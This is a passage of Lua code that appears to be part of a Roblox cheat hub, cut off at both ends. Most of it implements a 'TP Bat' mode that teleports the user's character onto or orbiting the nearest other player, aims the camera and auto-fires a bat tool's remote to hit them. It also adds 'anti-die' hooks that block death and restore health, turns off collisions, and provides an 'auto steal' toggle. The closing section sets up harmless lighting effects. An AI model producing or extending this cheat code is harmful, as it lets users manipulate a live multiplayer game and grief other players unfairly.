	local character, _, humanoid = getRig()
	if not character then return nil end
	for _, name in ipairs(BAT_NAMES) do
	local tool = character:FindFirstChild(name)
	if tool and tool:IsA("Tool") then return tool end
	end
	for _, child in ipairs(character:GetChildren()) do
	if child:IsA("Tool") then
	local name = child.Name:lower()
	if name:find("bat", 1, true) or name:find("slap", 1, true) then
	return child
	end
	end
	end
	local backpack = Player:FindFirstChildOfClass("Backpack")
	if backpack then
	local found = nil
	for _, name in ipairs(BAT_NAMES) do
	local tool = backpack:FindFirstChild(name)
	if tool and tool:IsA("Tool") then found = tool; break end
	end
	if not found then
	for _, child in ipairs(backpack:GetChildren()) do
	if child:IsA("Tool") then
	local name = child.Name:lower()
	if name:find("bat", 1, true) or name:find("slap", 1, true) then
	found = child
	break
	end
	end
	end
	end
	if found and equip and humanoid then
	pcall(function() humanoid:EquipTool(found) end)
	end
	return found
	end
	return nil
	end
	local function finiteVector(vector)
	return vector.X == vector.X and vector.Y == vector.Y and vector.Z == vector.Z
	and math.abs(vector.X) < 10000000
	and math.abs(vector.Y) < 10000000
	and math.abs(vector.Z) < 10000000
	end
	local function facingCFrame(position, lookTargetPos, fallbackLook, keepCF)
	local flat = Vector3.new(lookTargetPos.X - position.X, 0, lookTargetPos.Z - position.Z)
	if flat.Magnitude > 0.05 then
	return CFrame.lookAt(position, position + flat.Unit)
	end
	local flatFallback = fallbackLook and Vector3.new(fallbackLook.X, 0, fallbackLook.Z) or nil
	if flatFallback and flatFallback.Magnitude >= 0.01 then
	return CFrame.lookAt(position, position + flatFallback.Unit)
	end
	if keepCF then
	local _, yaw = keepCF:ToEulerAnglesYXZ()
	return CFrame.new(position) * CFrame.Angles(0, yaw, 0)
	end
	return CFrame.new(position)
	end
	local function isInsideAllowedArea(position)
	return position ~= nil
	end
	local function clearLastTargetMarker() end
	local function targetAlive(player, myRoot)
	if not player or player.Parent ~= Players or not player.Character then return false end
	local root = player.Character:FindFirstChild("HumanoidRootPart")
	local humanoid = player.Character:FindFirstChildOfClass("Humanoid")
	if not root or not humanoid or humanoid.Health <= 0 or not finiteVector(root.Position) then
	return false
	end
	local sample = tpBatState.samples[player]
	return _G.__ExoticTPBatIsInsideMap(root.Position)
	or (sample ~= nil and sample.safeCFrame ~= nil)
	end
	local function getRememberedTargetCFrame(player, myRoot)
	local sample = player and tpBatState.samples[player]
	local saved = sample and sample.safeCFrame
	if saved and isInsideAllowedArea(saved.Position)
	and (not myRoot or isInsideAllowedArea(saved.Position)) then
	return saved
	end
	return nil
	end
	local function closestTarget(myRoot)
	local closest = nil
	local closestDistance = math.huge
	for _, player in ipairs(Players:GetPlayers()) do
	if player ~= Player and targetAlive(player, myRoot) then
	local root = player.Character:FindFirstChild("HumanoidRootPart")
	if root then
	local distance = (root.Position - myRoot.Position).Magnitude
	if distance < closestDistance then
	closest = player
	closestDistance = distance
	end
	end
	end
	end
	if closest then
	tpBatState.target = closest
	_G.__ExoticTPBatTrackTarget(closest)
	end
	return closest
	end
	local function getTPBatDistance()
	return 3
	end
	local function swingBat()
	local now = tick()
	if tpBatState.swingLocked or now < tpBatState.nextSwingAt then return end
	tpBatState.swingLocked = true
	tpBatState.nextSwingAt = now + TP_BAT_COOLDOWN
	pcall(function()
	local character = Player.Character
	if not character then return end
	local tool = findBat(true)
	if not tool then return end
	if tool.Parent ~= character then
	local humanoid = character:FindFirstChildOfClass("Humanoid")
	if humanoid then humanoid:EquipTool(tool) end
	end
	tool:Activate()
	local remote = tool:FindFirstChildWhichIsA("RemoteEvent", true)
	if remote then pcall(function() remote:FireServer() end) end
	end)
	task.delay(TP_BAT_COOLDOWN, function()
	tpBatState.swingLocked = false
	end)
	end
	local function desktopHeartbeatStep()
	if not tpBatState.enabled then return end
	local character, root, humanoid = getRig()
	if not character or not root or not humanoid or humanoid.Health <= 0 then return end
	if followPreservedMarker(root) then
	swingBat()
	return
	end
	if tpBatState.previousAutoRotate == nil then tpBatState.previousAutoRotate = humanoid.AutoRotate end
	humanoid.AutoRotate = false
	findBat(true)
	local target = closestTarget(root)
	if target then
	local targetRoot = target.Character and target.Character:FindFirstChild("HumanoidRootPart")
	local rememberedCFrame = getRememberedTargetCFrame(target, root)
	if not targetRoot or not finiteVector(targetRoot.Position) then return end
	if not _G.__ExoticTPBatIsInsideMap(targetRoot.Position) then
	_G.__ExoticTPBatForceMarker(target, rememberedCFrame)
	if followPreservedMarker(root) then swingBat() end
	return
	end
	local targetCFrame = targetRoot.CFrame
	local sample = tpBatState.samples[target] or {}
	tpBatState.samples[target] = sample
	sample.safeCFrame = targetRoot.CFrame
	sample.safePosition = targetRoot.Position
	local targetPos = targetCFrame.Position + Vector3.new(0, 0.9, 0)
	local targetLook = targetCFrame.LookVector
		if (root.Position - targetPos).Magnitude > getTPBatDistance() then
		safeTeleport(root, facingCFrame(targetPos, targetCFrame.Position, targetLook, root.CFrame))
		else
		safeTeleport(root, facingCFrame(root.Position, targetCFrame.Position, targetLook, root.CFrame))
		end
	local cam = workspace.CurrentCamera
	if cam then
	pcall(function() cam.CFrame = CFrame.new(cam.CFrame.Position, targetCFrame.Position) end)
	end
	swingBat()
	end
	end
	local function zurichV2HeartbeatStep()
	if not tpBatState.enabled then return end
	local character, root, humanoid = getRig()
	if not character or not root or not humanoid or humanoid.Health <= 0 then return end
	if followPreservedMarker(root) then
	swingBat()
	return
	end
	if tpBatState.previousAutoRotate == nil then tpBatState.previousAutoRotate = humanoid.AutoRotate end
	humanoid.AutoRotate = false
	local target = closestTarget(root)
	if not target then return end
	local targetRoot = target.Character and target.Character:FindFirstChild("HumanoidRootPart")
	local rememberedCFrame = getRememberedTargetCFrame(target, root)
	local targetCFrame = targetRoot and targetRoot.CFrame or rememberedCFrame
	local usingRememberedPosition = not targetRoot
	local markerTrigger = false
	if targetRoot then
	local sample = tpBatState.samples[target] or {}
	tpBatState.samples[target] = sample
	markerTrigger = targetRoot.Position.Y < -9
	or not _G.__ExoticTPBatIsInsideMap(targetRoot.Position)
	or not finiteVector(targetRoot.Position)
	local validSnapshot = finiteVector(targetRoot.Position)
	and _G.__ExoticTPBatIsInsideMap(targetRoot.Position)
	if validSnapshot then
	sample.safeCFrame = targetRoot.CFrame
	sample.safePosition = targetRoot.Position
	else
	targetCFrame = rememberedCFrame
	usingRememberedPosition = true
	end
	end
	if not targetCFrame then return end
	if usingRememberedPosition and markerTrigger then
	_G.__ExoticTPBatForceMarker(target, targetCFrame)
	if followPreservedMarker(root) then
	swingBat()
	return
	end
	end
	local targetPosition = targetCFrame.Position
	if not usingRememberedPosition then
	targetPosition = targetPosition + Vector3.new(0, 0.9, 0)
	end
	local engagement
	if (root.Position - targetPosition).Magnitude > getTPBatDistance() then
	engagement = facingCFrame(targetPosition, targetCFrame.Position, targetCFrame.LookVector, root.CFrame)
	else
	engagement = facingCFrame(root.Position, targetCFrame.Position, targetCFrame.LookVector, root.CFrame)
	end
	safeTeleport(root, engagement)
	local camera = workspace.CurrentCamera
	if camera then
	pcall(function() camera.CFrame = CFrame.new(camera.CFrame.Position, targetCFrame.Position) end)
	end
	swingBat()
	end
	local function inspectMobileTarget(player, targetRoot, myRoot)
	if not targetAlive(player, myRoot) or not targetRoot then return true, nil end
	local now = tick()
	local position = targetRoot.Position
	local velocity = targetRoot.AssemblyLinearVelocity
	local sample = tpBatState.samples[player] or {}
	tpBatState.samples[player] = sample
	local destroyHeight = workspace.FallenPartsDestroyHeight or -500
	local voidFloor = math.max(destroyHeight + 90, -50)
	local deltaTime = sample.time and math.max(now - sample.time, 1 / 240) or math.huge
	local delta = sample.position and (position - sample.position) or Vector3.zero
	local impossibleStep = sample.position ~= nil and deltaTime < 0.4 and (delta.Magnitude > 90 or math.abs(delta.Y) > 38)
	local badVelocity = not finiteVector(velocity) or velocity.Magnitude > 100 or math.abs(velocity.Y) > 150
	local badPosition = not finiteVector(position) or position.Y <= voidFloor or position.Y > 650 or (myRoot and (position - myRoot.Position).Magnitude > 4000)
	if badPosition or badVelocity or impossibleStep then
	sample.suspiciousUntil = now + 1.35
	elseif now >= (sample.suspiciousUntil or 0) then
	sample.safePosition = position
	sample.safeCFrame = targetRoot.CFrame
	end
	sample.position = position
	sample.time = now
	return now < (sample.suspiciousUntil or 0), sample
	end
	local function guardMobileAgainstVoid(root, humanoid, targetRoot)
	local now = tick()
	local position = root.Position
	local velocity = root.AssemblyLinearVelocity
	local destroyHeight = workspace.FallenPartsDestroyHeight or -500
	local voidFloor = math.max(destroyHeight + 80, -55)
	local deltaTime = now - (tpBatState.lastSampleTime or now)
	local suddenDrop = tpBatState.lastPosition and deltaTime <= 0.35 and position.Y < tpBatState.lastPosition.Y - 40
	local suddenRise = tpBatState.lastPosition and deltaTime <= 0.35 and position.Y > tpBatState.lastPosition.Y + 25
	local forcedLaunch = math.abs(velocity.Y) > 90 or velocity.Magnitude > 450
	local invalidHeight = position.Y <= voidFloor or position.Y > 400
	local recovering = now < tpBatState.recoverUntil
	if invalidHeight or suddenDrop or suddenRise or forcedLaunch then
	local recovery = tpBatState.lastSafeCFrame
	if targetRoot and targetRoot.Parent and targetRoot.Position.Y > voidFloor + 10 and targetRoot.Position.Y < 350 then
	local positionOnTarget = targetRoot.Position + Vector3.new(0, 0.9, 0)
	recovery = facingCFrame(positionOnTarget, targetRoot.Position, targetRoot.CFrame.LookVector)
	end
	pcall(function()
	root.AssemblyLinearVelocity = Vector3.zero
	root.AssemblyAngularVelocity = Vector3.zero
	humanoid.PlatformStand = false
	humanoid.Sit = false
	humanoid.AutoRotate = true
	humanoid:ChangeState(Enum.HumanoidStateType.GettingUp)
	if recovery then safeTeleport(root, recovery) end
	end)
	tpBatState.recoverUntil = now + 0.55
	tpBatState.physicsPauseUntil = now + 0.20
	recovering = true
	elseif not recovering and position.Y > voidFloor + 15 and math.abs(velocity.Y) < 85 and position.Y < 250 then
	tpBatState.lastSafeCFrame = root.CFrame
	end
	if recovering then
	pcall(function()
	root.AssemblyLinearVelocity = Vector3.zero
	root.AssemblyAngularVelocity = Vector3.zero
	if targetRoot and targetRoot.Parent and targetRoot.Position.Y > voidFloor + 10 and targetRoot.Position.Y < 350 then
	safeTeleport(root, facingCFrame(targetRoot.Position + Vector3.new(0, 0.9, 0), targetRoot.Position, targetRoot.CFrame.LookVector))
	elseif tpBatState.lastSafeCFrame then
	safeTeleport(root, facingCFrame(root.Position, root.Position, nil, tpBatState.lastSafeCFrame))
	end
	end)
	end
	tpBatState.lastPosition = root.Position
	tpBatState.lastSampleTime = now
	return recovering
	end
	local function mobileHeartbeatStep()
	if not tpBatState.enabled then return end
	local character, root, humanoid = getRig()
	if not character or not root or not humanoid or humanoid.Health <= 0 then return end
	if followPreservedMarker(root) then
	swingBat()
	return
	end
	if tpBatState.previousAutoRotate == nil then tpBatState.previousAutoRotate = humanoid.AutoRotate end
	humanoid.AutoRotate = false
	findBat(true)
	local target = closestTarget(root)
	if target then
	local targetRoot = target.Character and target.Character:FindFirstChild("HumanoidRootPart")
	local rememberedCFrame = getRememberedTargetCFrame(target, root)
	local targetLeftMap = targetRoot and not _G.__ExoticTPBatIsInsideMap(targetRoot.Position)
	if targetLeftMap then targetRoot = nil end
	if targetRoot or rememberedCFrame then
	local suspicious, sample = false, tpBatState.samples[target]
	if targetRoot then suspicious, sample = inspectMobileTarget(target, targetRoot, root) end
	if guardMobileAgainstVoid(root, humanoid, suspicious and nil or targetRoot) then
	swingBat()
	return
	end
	local targetPosition
	if suspicious then
	targetPosition = sample and sample.safePosition
	if not targetPosition and tpBatState.lastSafeCFrame then targetPosition = tpBatState.lastSafeCFrame.Position end
	if not targetPosition then targetPosition = root.Position end
	elseif targetRoot then
	local velocity = targetRoot.AssemblyLinearVelocity
	local prediction = Vector3.new(velocity.X, 0, velocity.Z) * 0.05
	targetPosition = targetRoot.Position + Vector3.new(0, 0.9, 0) + prediction
	else
	targetPosition = rememberedCFrame.Position
	end
	if targetRoot and not suspicious and targetPosition.Y < -20 then
	targetPosition = Vector3.new(targetPosition.X, root.Position.Y, targetPosition.Z)
	end
	local targetCFrame = targetRoot and targetRoot.CFrame or rememberedCFrame
	local engagement = facingCFrame(targetPosition, targetCFrame.Position, targetCFrame.LookVector, tpBatState.lastSafeCFrame)
	safeTeleport(root, engagement)
	pcall(function()
	if targetRoot then
	local targetVelocity = targetRoot.AssemblyLinearVelocity
	root.AssemblyLinearVelocity = Vector3.new(targetVelocity.X, 0, targetVelocity.Z)
	end
	root.AssemblyAngularVelocity = Vector3.zero
	end)
	tpBatState.lastSafeCFrame = engagement
	local camera = workspace.CurrentCamera
	if camera then pcall(function() camera.CFrame = CFrame.new(camera.CFrame.Position, targetCFrame.Position) end) end
	swingBat()
	end
	end
	end
	local function selectedHeartbeatStep()
		return desktopHeartbeatStep()
	end
	local function stopTPBat()
	local wasEnabled = tpBatState.enabled
	local stopGeneration = tpBatState.returnGeneration
	clearMarkerBodyLock()
	tpBatState.enabled = false
	if tpBatState.heartbeat then
	tpBatState.heartbeat:Disconnect()
	tpBatState.heartbeat = nil
	end
	tpBatState.target = nil
	tpBatState.samples = {}
	tpBatState.swingLocked = false
	local _, root, humanoid = getRig()
	if root then
	local velocity = root.AssemblyLinearVelocity
	local horizontal = Vector3.new(velocity.X, 0, velocity.Z)
	if horizontal.Magnitude > 120 then horizontal = horizontal.Unit * 120 end
	root.AssemblyLinearVelocity = Vector3.new(horizontal.X, math.clamp(velocity.Y, -50, 50), horizontal.Z)
	root.AssemblyAngularVelocity = Vector3.zero
	end
	if humanoid then
	humanoid.AutoRotate = tpBatState.previousAutoRotate == nil and true or tpBatState.previousAutoRotate
	pcall(function()
	humanoid.PlatformStand = false
	humanoid.Sit = false
	local state = humanoid:GetState()
	if state == Enum.HumanoidStateType.Physics
	or state == Enum.HumanoidStateType.Ragdoll
	or state == Enum.HumanoidStateType.FallingDown then
	humanoid:ChangeState(Enum.HumanoidStateType.GettingUp)
	humanoid:ChangeState(Enum.HumanoidStateType.Running)
	end
	local camera = workspace.CurrentCamera
	if camera then camera.CameraSubject = humanoid end
	end)
	end
	tpBatState.previousAutoRotate = nil
	if wasEnabled and root then
	task.spawn(function()
	for _ = 1, 12 do
	RunService.Heartbeat:Wait()
	if tpBatState.enabled or tpBatState.returnGeneration ~= stopGeneration then return end
	if _G.__EXOTIC_STATE ~= exoticRuntimeState then return end
	local _, currentRoot, currentHumanoid = getRig()
	if currentRoot ~= root or not currentHumanoid or currentHumanoid.Health <= 0 then return end
	local currentVelocity = currentRoot.AssemblyLinearVelocity
	local currentHorizontal = Vector3.new(currentVelocity.X, 0, currentVelocity.Z)
	if currentHorizontal.Magnitude > 120 then currentHorizontal = currentHorizontal.Unit * 120 end
	currentRoot.AssemblyLinearVelocity = Vector3.new(currentHorizontal.X, math.clamp(currentVelocity.Y, -50, 50), currentHorizontal.Z)
	currentRoot.AssemblyAngularVelocity = Vector3.zero
	end
	end)
	end
	if wasEnabled then
	task.delay(0.4, function()
	if tpBatState.enabled or tpBatState.returnGeneration ~= stopGeneration then return end
	if _G.__EXOTIC_STATE ~= exoticRuntimeState then return end
	pcall(function() if _G.__ExoticAntiDieSet then _G.__ExoticAntiDieSet(false) end end)
	end)
	else
	pcall(function() if _G.__ExoticAntiDieSet then _G.__ExoticAntiDieSet(false) end end)
	end
	end
	local function startTPBat()
	if tpBatState.enabled then return end
	tpBatState.returnGeneration = (tpBatState.returnGeneration or 0) + 1
	if toggleStates["Autoplay"] and _G.__stopAutoplay then _G.__stopAutoplay() end
	tpBatState.enabled = true
	pcall(function() if _G.__ExoticAntiDieSet then _G.__ExoticAntiDieSet(true) end end)
	tpBatState.target = nil
	tpBatState.samples = {}
	tpBatState.swingLocked = false
	tpBatState.nextSwingAt = 0
	tpBatState.lastPosition = nil
	tpBatState.lastSampleTime = tick()
		tpBatState.recoverUntil = 0
		tpBatState.physicsPauseUntil = 0
		tpBatState.startingUntil = tick() + 0.35
	local _, root, humanoid = getRig()
	if root then
	if root.Position.Y > -30 then tpBatState.lastSafeCFrame = root.CFrame end
	end
	if humanoid then tpBatState.previousAutoRotate = humanoid.AutoRotate end
		if tpBatState.heartbeat then tpBatState.heartbeat:Disconnect() end
		tpBatState.heartbeat = RunService.Heartbeat:Connect(selectedHeartbeatStep)
		task.spawn(function() pcall(selectedHeartbeatStep) end)
	end
	local cursedDirectBat = {
		enabled = false,
		connection = nil,
		hitCooldown = false,
		antiDieConnections = {},
		orbitAngle = 0,
		orbitRadius = 4.2,
		orbitSpeed = 80,
		velocityHistory = setmetatable({}, {__mode = "k"}),
		currentTarget = nil,
	}
	local function cursedDisconnectAntiDie()
		for _, connection in ipairs(cursedDirectBat.antiDieConnections) do
			pcall(function() connection:Disconnect() end)
		end
		cursedDirectBat.antiDieConnections = {}
	end
	local function cursedHookAntiDie(character)
		cursedDisconnectAntiDie()
		if not cursedDirectBat.enabled or not character then return end
		local humanoid = character:FindFirstChildOfClass("Humanoid")
		if not humanoid then return end
		pcall(function()
			humanoid.BreakJointsOnDeath = false
			humanoid:SetStateEnabled(Enum.HumanoidStateType.Dead, false)
			humanoid:SetStateEnabled(Enum.HumanoidStateType.Dying, false)
		end)
		cursedDirectBat.antiDieConnections[#cursedDirectBat.antiDieConnections + 1] = humanoid:GetPropertyChangedSignal("Health"):Connect(function()
			if cursedDirectBat.enabled and humanoid.Parent and humanoid.Health <= 0 then
				pcall(function()
					humanoid.Health = humanoid.MaxHealth
					humanoid:ChangeState(Enum.HumanoidStateType.Running)
				end)
			end
		end)
	end
	local function cursedFindBat()
		local character = Player.Character
		if not character then return nil end
		local function isBat(item)
			local name = item.Name:lower()
			return item:IsA("Tool") and (name:find("bat") or name:find("slap"))
		end
		for _, child in ipairs(character:GetChildren()) do
			if isBat(child) then return child end
		end
		local backpack = Player:FindFirstChildOfClass("Backpack")
		if backpack then
			for _, child in ipairs(backpack:GetChildren()) do
				if isBat(child) then
					local humanoid = character:FindFirstChildOfClass("Humanoid")
					if humanoid then pcall(function() humanoid:EquipTool(child) end) end
					return child
				end
			end
		end
		return nil
	end
	local function cursedNearestPlayerTarget(root)
		local target, distance = nil, math.huge
		for _, otherPlayer in ipairs(Players:GetPlayers()) do
			local character = otherPlayer ~= Player and otherPlayer.Character
			local otherRoot = character and character:FindFirstChild("HumanoidRootPart")
			local humanoid = character and character:FindFirstChildOfClass("Humanoid")
			if otherRoot and humanoid and humanoid.Health > 0 then
				local candidatePosition = otherRoot.Position
				local antiVoidPosition = _G.__ExoticAntiVoidPositionForPlayer
				if type(antiVoidPosition) == "function" then
					local ok, position = pcall(antiVoidPosition, otherPlayer, candidatePosition)
					if ok and typeof(position) == "Vector3" then candidatePosition = position end
				end
				local candidateDistance = (root.Position - candidatePosition).Magnitude
				if candidateDistance < distance then
					target, distance = otherPlayer, candidateDistance
				end
			end
		end
		return target, distance
	end
	local function cursedSwing()
		if cursedDirectBat.hitCooldown then return end
		cursedDirectBat.hitCooldown = true
		pcall(function()
			local bat = cursedFindBat()
			if not bat then return end
			bat:Activate()
			local remote = bat:FindFirstChildWhichIsA("RemoteEvent")
			if remote then remote:FireServer() end
		end)
		task.delay(0.08, function() cursedDirectBat.hitCooldown = false end)
	end
	local function cursedTPBatTick(dt)
		if not cursedDirectBat.enabled then return end
		if _G.__ExoticRagdollTPBusy or _G.__ExoticInstaResetBusy then return end
		local character = Player.Character
		local root = character and character:FindFirstChild("HumanoidRootPart")
		local humanoid = character and character:FindFirstChildOfClass("Humanoid")
		if not root or not humanoid or humanoid.Health <= 0 then return end
		local bat = cursedFindBat()
		if bat and bat.Parent ~= character then pcall(function() humanoid:EquipTool(bat) end) end
		local target, distance = cursedNearestPlayerTarget(root)
		local targetRoot = target and target.Character and target.Character:FindFirstChild("HumanoidRootPart")
		if not targetRoot or distance > 100 then return end
		local targetPosition = targetRoot.Position
		local targetIsGhost = false
		local antiVoidPosition = _G.__ExoticAntiVoidPositionForPlayer
		if type(antiVoidPosition) == "function" then
			local ok, position, isGhost = pcall(antiVoidPosition, target, targetPosition)
			if ok and typeof(position) == "Vector3" then
				targetPosition = position
				targetIsGhost = isGhost == true
			end
		end
		local selectedVersion = math.clamp(math.floor(tonumber(_G.__batVersion) or 1), 1, 2)
		if selectedVersion == 1 then
			local targetOffset = targetRoot.CFrame.LookVector * 3
			root.CFrame = CFrame.new(targetPosition - targetOffset + Vector3.new(0, 0.9, 0), targetPosition)
			root.AssemblyLinearVelocity = targetIsGhost and Vector3.zero or targetRoot.AssemblyLinearVelocity
			root.AssemblyAngularVelocity = Vector3.zero
		else
			local frameDt = (type(dt) == "number" and dt > 0 and dt < 0.1) and dt or (1 / 60)
			local now = os.clock()
			local flatVelocity = Vector3.zero
			if not targetIsGhost then
				local velocity = targetRoot.AssemblyLinearVelocity or Vector3.zero
				local previous = cursedDirectBat.velocityHistory[targetRoot]
				if previous then
					local sampleDt = now - previous.time
					if sampleDt > 0.004 and sampleDt < 0.5 then
						local measured = (targetPosition - previous.position) / sampleDt
						if measured.Magnitude < 180 then
							local blend = math.clamp(sampleDt * 12, 0.2, 0.85)
							velocity = (previous.velocity or velocity):Lerp(measured, blend)
						end
					end
				end
				cursedDirectBat.velocityHistory[targetRoot] = {time = now, position = targetPosition, velocity = velocity}
				flatVelocity = Vector3.new(velocity.X, 0, velocity.Z)
				if flatVelocity.Magnitude > 110 then flatVelocity = flatVelocity.Unit * 110 end
			end
			if cursedDirectBat.currentTarget ~= targetRoot then
				cursedDirectBat.currentTarget = targetRoot
				cursedDirectBat.orbitAngle = 0
			end
			local predicted = targetPosition + Vector3.new(0, 0.9, 0) + flatVelocity * 0.05
			cursedDirectBat.orbitAngle = (cursedDirectBat.orbitAngle or 0) + cursedDirectBat.orbitSpeed * frameDt
			local angle = cursedDirectBat.orbitAngle
			local orbitPosition = predicted + Vector3.new(
				math.cos(angle) * cursedDirectBat.orbitRadius,
				0,
				math.sin(angle) * cursedDirectBat.orbitRadius
			)
			root.CFrame = CFrame.new(orbitPosition, predicted)
			root.AssemblyLinearVelocity = Vector3.zero
			root.AssemblyAngularVelocity = Vector3.zero
		end
		local camera = workspace.CurrentCamera
		if camera then camera.CFrame = CFrame.new(camera.CFrame.Position, targetPosition) end
		cursedSwing()
		for _, part in ipairs(character:GetDescendants()) do
			if part:IsA("BasePart") then part.CanCollide = false end
		end
	end
	local function cursedSetTPBatEnabled(active)
		active = active == true
		cursedDirectBat.enabled = active
		if cursedDirectBat.connection then
			cursedDirectBat.connection:Disconnect()
			cursedDirectBat.connection = nil
		end
		cursedDisconnectAntiDie()
		if active then
			cursedHookAntiDie(Player.Character)
			cursedDirectBat.connection = RunService.Heartbeat:Connect(cursedTPBatTick)
		end
		return cursedDirectBat.enabled
	end
	_G.__ExoticTrackConn(Player.CharacterAdded:Connect(function(character)
		if cursedDirectBat.enabled then
			task.wait(0.1)
			cursedHookAntiDie(character)
		end
	end))
	FeaturePostToggle["TP Bat"] = function(active)
		_G.__ExoticTPBatActive = active == true
		if active then
			deactivateOtherAimbots("TP Bat")
			_G.__deactivateBatExclusive("TP Bat")
		end
		local r = cursedSetTPBatEnabled(active)
		return r
	end
	_G.__ExoticSetTPBatVersion = function(version)
		_G.__batVersion = math.clamp(math.floor(tonumber(version) or 1), 1, 2)
		cursedDirectBat.orbitAngle = 0
		cursedDirectBat.currentTarget = nil
		table.clear(cursedDirectBat.velocityHistory)
		if cursedDirectBat.enabled then pcall(cursedTPBatTick, 1 / 60) end
		pcall(saveConfig)
		return _G.__batVersion
	end
	_G.__ExoticTrackStopper(function()
		pcall(cursedSetTPBatEnabled, false)
		pcall(stopTPBat)
		pcall(clearLastTargetMarker)
	end)
	_G.ExoticAutoBat = {
	GetVersion = function() return math.clamp(math.floor(tonumber(_G.__batVersion) or 1), 1, 2) end,
	SetVersion = function(version)
	return _G.__ExoticSetTPBatVersion(version)
	end,
	GetV2Distance = getTPBatDistance,
	SetV2Distance = function(_)
	_G.__tpBatV2Distance = 3
	return 3
	end,
	SetEnabled = function(active)
	active = active == true
	toggleStates["TP Bat"] = active
	if toggleStateSetters["TP Bat"] then pcall(toggleStateSetters["TP Bat"], active) end
	FeaturePostToggle["TP Bat"](active)
	if toggleVisualUpdaters["TP Bat"] then pcall(toggleVisualUpdaters["TP Bat"]) end
	saveConfig()
		return cursedDirectBat.enabled
	end,
	Toggle = function()
	return _G.ExoticAutoBat.SetEnabled(not (toggleStates["TP Bat"] == true))
	end,
	Stop = function() pcall(cursedSetTPBatEnabled, false) end,
	}
	end
end)()
	local farmingSection = combatSection
	local dropRow = makeToggle(farmingSection, "Drop", "Drop")
	pcall(function() styleSmallToggle(dropRow) end)
	local autoGrabRow = makeToggle(farmingSection, "Auto Grab", "auto steal")
	pcall(function() styleSmallToggle(autoGrabRow) end)
	do
		_G._ExoticVivid = _G._ExoticVivid or {
			saturation = 0.6,
			bloomIntensity = 0.8,
			bloomSize = 24,
			dofFocus = 25,
			sunIntensity = 0.2,
		}
		local vividEnabled = false
		local vividContrastConn = nil
		local function enableVividGraphics()
			vividEnabled = true
			for _, child in ipairs(Lighting:GetChildren()) do
				if child:GetAttribute("_ExoticVivid") then pcall(function() child:Destroy() end) end
			end
			local color = Instance.new("ColorCorrectionEffect")
			color:SetAttribute("_ExoticVivid", true)
			color.Parent = Lighting
			color.Saturation = _G._ExoticVivid.saturation
			color.Contrast = 0.4
			color.Brightness = 0.05
			color.TintColor = Color3.fromRGB(255, 240, 220)
			local bloom = Instance.new("BloomEffect")
			bloom:SetAttribute("_ExoticVivid", true)
			bloom.Parent = Lighting
			bloom.Intensity = _G._ExoticVivid.bloomIntensity
			bloom.Size = _G._ExoticVivid.bloomSize
			bloom.Threshold = 1
			local atmosphere = Instance.new("Atmosphere")
			atmosphere:SetAttribute("_ExoticVivid", true)
			atmosphere.Parent = Lighting
			atmosphere.Density = 0.3
			atmosphere.Offset = 0.25
			atmosphere.Color = Color3.fromRGB(199, 199, 255)
			atmosphere.Decay = Color3.fromRGB(106, 112, 125)
			atmosphere.Glare = 0.2
			atmosphere.Haze = 1
			local sun = Instance.new("SunRaysEffect")
			sun:SetAttribute("_ExoticVivid", true)
			sun.Parent = Lighting
			sun.Intensity = _G._ExoticVivid.sunIntensity
			sun.Spread = 0.8
			local dof = Instance.new("DepthOfFieldEffect")
			dof:SetAttribute("_ExoticVivid", true)
			dof.Parent = Lighting
			dof.FocusDistance = _G._ExoticVivid.dofFocus
			dof.InFocusRadius = 10
			dof.NearIntensity = 0.2
			dof.FarIntensity = 0.4
			if vividContrastConn then pcall(function() task.cancel(vividContrastConn) end) vividContrastConn = nil end
			vividContrastConn = task.spawn(function()
				while vividEnabled do
					if color and color.Parent then
						color.Contrast = 0.35 + math.sin(tick() * 2) * 0.05
					end
					task.wait(0.12) -- FPS FIX: was 30 Lighting writes/sec forever
				end
			end)
		end
		local function disableVividGraphics()
			vividEnabled = false
			if _G.__ExoticReleaseGraphics then _G.__ExoticReleaseGraphics("Vivid Graphics") end
			if vividContrastConn then
				pcall(function() task.cancel(vividContrastConn) end)
				vividContrastConn = nil
			end
			for _, child in ipairs(Lighting:GetChildren()) do
				if child:GetAttribute("_ExoticVivid") then
					pcall(function() child:Destroy() end)
				end
			end
		end
		FeaturePostToggle["Vivid Graphics"] = function(active)
			if active then if _G.__ExoticExclusiveGraphics then _G.__ExoticExclusiveGraphics("Vivid Graphics") end enableVividGraphics() else disableVividGraphics() end
		end
		_G.__ExoticTrackStopper(disableVividGraphics)
		do
			local SAT_TAG = "ExoticSaturatedColors"
			local satEnabled = false
			local satLoop = nil
			local function clearSaturatedColors()
				if satLoop then pcall(function() task.cancel(satLoop) end) satLoop = nil end
				for _, child in ipairs(Lighting:GetChildren()) do
					if child:GetAttribute(SAT_TAG) then pcall(function() child:Destroy() end) end
				end
			end
			local function enableSaturatedColors()
				clearSaturatedColors()
				satEnabled = true
				local color = Instance.new("ColorCorrectionEffect")
				color:SetAttribute(SAT_TAG, true)
				color.Name = "ExoticSatColorCorrection"
				color.Saturation = 0.6
				color.Contrast = 0.4
				color.Brightness = 0.05
				color.TintColor = Color3.fromRGB(255, 240, 220)
				color.Parent = Lighting
				local bloom = Instance.new("BloomEffect")
				bloom:SetAttribute(SAT_TAG, true)
				bloom.Name = "ExoticSatBloom"
				bloom.Intensity = 0.8
				bloom.Size = 24
				bloom.Threshold = 1
				bloom.Parent = Lighting
				local atmosphere = Instance.new("Atmosphere")
				atmosphere:SetAttribute(SAT_TAG, true)
				atmosphere.Name = "ExoticSatAtmosphere"
				atmosphere.Density = 0.3
				atmosphere.Offset = 0.25
				atmosphere.Color = Color3.fromRGB(199, 199, 255)
				atmosphere.Decay = Color3.fromRGB(106, 112, 125)
				atmosphere.Glare = 0.2
				atmosphere.Haze = 1
				atmosphere.Parent = Lighting
				local sun = Instance.new("SunRaysEffect")
				sun:SetAttribute(SAT_TAG, true)
				sun.Name = "ExoticSatSunRays"
				sun.Intensity = 0.2
				sun.Spread = 0.8
				sun.Parent = Lighting
				local dof = Instance.new("DepthOfFieldEffect")
				dof:SetAttribute(SAT_TAG, true)
				dof.Name = "ExoticSatDOF"
				dof.FocusDistance = 25
				dof.InFocusRadius = 10
				dof.NearIntensity = 0.2
				dof.FarIntensity = 0.4
				dof.Parent = Lighting
				satLoop = task.spawn(function()
					while satEnabled do
						if color and color.Parent then
							color.Contrast = 0.35 + math.sin(tick() * 2) * 0.05
						end
						task.wait(0.12)
					end
				end)
			end
			local function disableSaturatedColors()
				satEnabled = false
				clearSaturatedColors()
			end
			FeaturePostToggle["Saturated Colors"] = function(active)
			active = false -- Saturated Colors removed
				if active then
					for _, other in ipairs({"Vivid Graphics", "Anti Lag", "Potato Graphics", "Optimizer"}) do
